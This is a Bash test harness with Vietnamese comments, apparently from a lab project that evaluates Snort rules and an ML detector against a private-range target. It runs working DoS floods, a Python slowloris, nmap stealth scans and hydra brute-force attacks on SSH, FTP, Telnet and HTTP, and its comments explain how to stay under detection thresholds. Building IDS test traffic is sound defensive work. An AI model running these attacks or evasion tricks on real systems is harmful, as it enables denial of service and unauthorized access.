#!/usr/bin/env bash
# test_attacks.sh.
# Phủ toàn bộ rule tự viết, và (tuỳ chọn) 4 tấn công mà Snort KHÔNG có rule để thử nhánh ML.
# Cần cài: sudo apt-get install -y hping3 nmap hydra apache2-utils python3
#
# Dùng:    sudo bash scripts/test_attacks.sh [target-ip] [tuỳ chọn]   (mặc định: 192.168.189.138)
#   --rounds N       chạy lặp N vòng (mặc định 1)
#   --pause S        nghỉ S giây giữa hai vòng (mặc định 120, để các vòng rơi vào phút khác nhau)
#   --unknown        chạy 13 bước có rule + 4 bước không có rule
#   --only-unknown   chỉ chạy 4 bước không có rule
#   vd:    sudo bash scripts/test_attacks.sh 192.168.189.138 --rounds 3 --unknown
#
# 4 bước không có rule (cùng 3 nhóm tấn công, nhưng nằm ngoài các rule hiện có):
#   ack_flood         TCP ACK flood     — rule flood chỉ bắt SYN (1000001) và RST (1000002)
#   icmp_ts_flood     ICMP timestamp    — rule 1000003 chỉ bắt itype:8 (echo request)
#   slowloris         slow HTTP DoS     — mở kết nối chậm (< 100 GET / 5 s) nên không chạm 1000006
#   http_signin_brute POST /signin      — URI không chứa "login" (1002004), không trả 401 (1002005)
#
# Ground-truth: mỗi bước tấn công ghi một dòng vào scripts/attack_logs/attack_<UTC>.csv,
# cùng cột với benign_traffic.sh để script đánh giá đọc chung:
#   start_utc,end_utc,label,client_ip,target_ip,activity,result
#   label    = loại tấn công (ddos | port-scan | brute-force), khớp category của Snort
#   activity = bước cụ thể (syn_flood, xmas_scan, ssh_brute, ack_flood, ...)
# Nhiều vòng ghi chung một file; mỗi vòng là các dòng riêng.
set -uo pipefail

TARGET="192.168.189.138"
ROUNDS=1
PAUSE=120
SET="known"          # known | all | unknown

usage() { sed -n '2,15p' "$0" | sed 's/^# \{0,1\}//'; exit "${1:-0}"; }
is_uint() { case "$1" in ""|*[!0-9]*) return 1 ;; esac; }

while [ $# -gt 0 ]; do
    case "$1" in
        --rounds)       ROUNDS="${2:-}"; shift 2 ;;
        --pause)        PAUSE="${2:-}"; shift 2 ;;
        --unknown)      SET="all"; shift ;;
        --only-unknown) SET="unknown"; shift ;;
        -h|--help)      usage ;;
        -*)             echo "Tuỳ chọn lạ: $1"; usage 1 ;;
        *)              TARGET="$1"; shift ;;
    esac
done
is_uint "$ROUNDS" && [ "$ROUNDS" -ge 1 ] || { echo "--rounds phải là số nguyên >= 1"; exit 1; }
is_uint "$PAUSE" || { echo "--pause phải là số giây (số nguyên >= 0)"; exit 1; }

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLIST="$SCRIPT_DIR/wordlists/small.txt"

command -v hping3 >/dev/null || { echo "Thiếu hping3: sudo apt-get install -y hping3"; exit 1; }
command -v nmap   >/dev/null || { echo "Thiếu nmap: sudo apt-get install -y nmap"; exit 1; }
command -v hydra  >/dev/null || { echo "Thiếu hydra: sudo apt-get install -y hydra"; exit 1; }
[ -f "$WORDLIST" ] || { echo "Thiếu wordlist: $WORDLIST"; exit 1; }
if [ "$SET" != "known" ]; then
    command -v python3 >/dev/null || { echo "Thiếu python3 (cho slowloris): sudo apt-get install -y python3"; exit 1; }
    command -v curl    >/dev/null || { echo "Thiếu curl: sudo apt-get install -y curl"; exit 1; }
fi

# --- Ground-truth ---
LOG_DIR="$SCRIPT_DIR/attack_logs"
mkdir -p "$LOG_DIR"
ATTACKER_IP="$(ip -4 route get "$TARGET" 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="src") print $(i+1)}')"
GT_FILE="$LOG_DIR/attack_$(date -u +%Y%m%dT%H%M%SZ).csv"
echo "start_utc,end_utc,label,client_ip,target_ip,activity,result" > "$GT_FILE"

now() { date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }

# step <label> <activity> <lệnh...>: chạy một bước tấn công, ghi lúc bắt đầu/kết thúc.
step() {
    local label="$1" activity="$2"; shift 2
    local start end
    start="$(now)"
    "$@"
    end="$(now)"
    echo "$start,$end,$label,$ATTACKER_IP,$TARGET,$activity,done" >> "$GT_FILE"
}

# Chạy bằng sudo -> file thuộc root; trả lại cho user gọi sudo để dễ xem/xoá.
give_back_log() { [ -n "${SUDO_USER:-}" ] && chown -R "$SUDO_USER:" "$LOG_DIR" 2>/dev/null; }
trap give_back_log EXIT

# --- Các bước tấn công ---

# Flood trong 5 giây (KHÔNG dùng -c để chắc chắn vượt ngưỡng detection_filter;
# timeout để tránh treo). hping3 --flood gửi hàng chục nghìn gói/giây.
flood() { timeout 5 sudo hping3 "$@" --flood "$TARGET" || true; }

dns_amplification() {
    sudo hping3 --udp -s 53 -k -p 40000 -d 600 -i u10000 -c 100 "$TARGET" 2>/dev/null || true
}

http_get_flood() {
    if command -v ab >/dev/null; then
        ab -n 3000 -c 50 "http://$TARGET/" >/dev/null 2>&1 || true
    else
        echo "       (không có 'ab': sudo apt-get install -y apache2-utils) — dùng curl vòng lặp"
        for _ in $(seq 400); do curl -s -o /dev/null -m 1 "http://$TARGET/" || true; done
    fi
}

ssh_brute() {
    # Ngưỡng rule SSH đã tăng (tinh chỉnh benign 11/12) nên 30 mật khẩu không còn đủ.
    # Danh sách 500 mật khẩu = small.txt + mật khẩu sinh tự động; rule chỉ cần hydra
    # chạy liên tục > 60 s nên tự ngắt sau 90 s, không cần thử hết.
    local list
    list="$(mktemp)"
    { cat "$WORDLIST"; for i in $(seq -w 1 1000); do echo "pass$i"; done; } \
        | grep -vxF "Kh0ngDoan@Duoc" | head -n 500 > "$list"
    # 16 luồng: với -t 4 hydra chỉ mở ~6-7 kết nối/phút (bằng admin bận) nên không vượt ngưỡng.
    timeout 90 sudo hydra -t 16 -l root -P "$list" "ssh://$TARGET" || true
    rm -f "$list"
}

http_login_post() {
    for _ in $(seq 20); do
        curl -s -o /dev/null -m 2 -d 'user=admin&pass=x' "http://$TARGET/login" || true
    done
}

rdp_flood() {
    local cr='\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00'
    for _ in $(seq 10); do
        printf "$cr" | timeout 2 bash -c "cat >/dev/tcp/$TARGET/3389" 2>/dev/null || true
    done
}

nmap_scan()        { sudo nmap "$1" -p 1-1024 "$TARGET"; }
ftp_brute()        { sudo hydra -t 4 -l test  -P "$WORDLIST" "ftp://$TARGET"; }
http_basic_brute() { sudo hydra -t 4 -l admin -P "$WORDLIST" "$TARGET" http-get /protected/; }
# hydra telnet hay bị treo 1 task sau khi đã thử xong -> tự ngắt sau 90 s
telnet_brute()     { timeout 90 sudo hydra -t 4 -l test -P "$WORDLIST" "telnet://$TARGET"; }

# --- Các bước KHÔNG có rule Snort ---

# Slowloris: mở dần nhiều kết nối HTTP, gửi header dở dang rồi cứ ~10 s gửi thêm một dòng
# header để giữ kết nối, chiếm hết worker của Apache. Mở chậm (~5 kết nối/s, tức ~25 GET / 5 s)
# để không chạm ngưỡng rule HTTP GET flood (100 GET / 5 s). Kết nối bị Apache cắt
# (mod_reqtimeout) thì mở lại.
slowloris() {
    python3 - "$TARGET" <<'PY'
import random, socket, sys, time
target, port = sys.argv[1], 80
want, duration, keepalive = 200, 90, 10
deadline = time.time() + duration
socks = []

def open_one():
    s = socket.create_connection((target, port), timeout=3)
    s.settimeout(3)
    s.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\nHost: {target}\r\n"
           "User-Agent: Mozilla/5.0\r\nAccept-Language: en-US,en;q=0.5\r\n".encode())
    return s

last_keep = time.time()
while time.time() < deadline:
    if len(socks) < want:
        try:
            socks.append(open_one())
        except OSError:
            pass
        time.sleep(0.2)                       # ~5 kết nối mới mỗi giây
    else:
        time.sleep(0.5)
    if time.time() - last_keep >= keepalive:
        last_keep = time.time()
        alive = []
        for s in socks:
            try:
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
                alive.append(s)
            except OSError:
                s.close()
        socks = alive
        print(f"       slowloris: {len(socks)} kết nối đang giữ", flush=True)
for s in socks:
    s.close()
PY
}

# Brute force form đăng nhập ở /signin: URI không có chữ "login" nên không chạm 1002004,
# Apache trả 404 (không phải 401) nên không chạm 1002005. 4 luồng song song, tối đa 60 s.
http_signin_brute() {
    local list
    list="$(mktemp)"
    { cat "$WORDLIST"; for i in $(seq -w 1 400); do echo "pass$i"; done; } > "$list"
    timeout 60 xargs -P 4 -I{} curl -s -o /dev/null -m 2 \
        --data-urlencode "user=admin" --data-urlencode "pass={}" "http://$TARGET/signin" \
        < "$list" || true
    rm -f "$list"
}

# --- Thứ tự chạy ---
# Mỗi bước: "<mô tả>|<label>|<activity>|<hàm hoặc lệnh> [tham số đơn giản]"
KNOWN_STEPS=(
    "DDoS: SYN flood              -> rule 1000001|ddos|syn_flood|flood -S -p 80"
    "DDoS: RST flood              -> rule 1000002|ddos|rst_flood|flood -R -p 80"
    "DDoS: ICMP flood             -> rule 1000003|ddos|icmp_flood|flood --icmp"
    "DDoS: UDP flood              -> rule 1000004|ddos|udp_flood|flood --udp -p 53"
    "DDoS: DNS amplification      -> rule 1000005 (phản hồi DNS lớn >512B, src port 53)|ddos|dns_amplification|dns_amplification"
    "DDoS: HTTP GET flood         -> rule 1000006|ddos|http_get_flood|http_get_flood"
    "Quét cổng: SYN scan          -> inspector port_scan|port-scan|syn_scan|nmap_scan -sS"
    "Quét cổng: FIN scan          -> rule 1001001|port-scan|fin_scan|nmap_scan -sF"
    "Quét cổng: XMAS scan         -> built-in 116:401|port-scan|xmas_scan|nmap_scan -sX"
    "Quét cổng: NULL scan         -> rule 1001003|port-scan|null_scan|nmap_scan -sN"
    "Brute force: SSH             -> rule 1002001/1002002 (500 mật khẩu, 16 luồng, tối đa 90 s)|brute-force|ssh_brute|ssh_brute"
    "Brute force: FTP             -> rule 1002003 (530 Login incorrect)|brute-force|ftp_brute|ftp_brute"
    "Brute force: HTTP Basic 401  -> rule 1002005|brute-force|http_basic_brute|http_basic_brute"
    "Brute force: HTTP login POST -> rule 1002004|brute-force|http_login_post|http_login_post"
    "Brute force: Telnet          -> rule 1002006 (tự ngắt sau 90 s)|brute-force|telnet_brute|telnet_brute"
    "Brute force: RDP conn flood  -> rule 1002007 (X.224 Connection Request)|brute-force|rdp_flood|rdp_flood"
)
UNKNOWN_STEPS=(
    "[không rule] DDoS: TCP ACK flood|ddos|ack_flood|flood -A -p 80"
    "[không rule] DDoS: ICMP timestamp flood|ddos|icmp_ts_flood|flood --icmp --icmptype 13"
    "[không rule] DDoS: Slowloris (200 kết nối, 90 s)|ddos|slowloris|slowloris"
    "[không rule] Brute force: POST /signin (4 luồng, 60 s)|brute-force|http_signin_brute|http_signin_brute"
)

STEPS=()
[ "$SET" != "unknown" ] && STEPS+=("${KNOWN_STEPS[@]}")
[ "$SET" != "known" ]   && STEPS+=("${UNKNOWN_STEPS[@]}")

echo "== Target: $TARGET  (attacker: $ATTACKER_IP) =="
echo "== Bộ tấn công: $SET (${#STEPS[@]} bước/vòng), $ROUNDS vòng, nghỉ $PAUSE s giữa các vòng =="
echo "== Ground-truth: $GT_FILE =="

for round in $(seq 1 "$ROUNDS"); do
    echo
    echo "======== Vòng $round/$ROUNDS ========"
    n=0
    for entry in "${STEPS[@]}"; do
        n=$((n + 1))
        IFS='|' read -r desc label activity cmd <<< "$entry"
        printf '[%d/%d] %s\n' "$n" "${#STEPS[@]}" "$desc"
        # shellcheck disable=SC2086  # cmd cố ý tách theo khoảng trắng
        step "$label" "$activity" $cmd
    done
    if [ "$round" -lt "$ROUNDS" ] && [ "$PAUSE" -gt 0 ]; then
        echo
        echo "== Nghỉ $PAUSE s trước vòng tiếp theo =="
        sleep "$PAUSE"
    fi
done

echo
echo "Xong $ROUNDS vòng. Ground-truth: $GT_FILE"
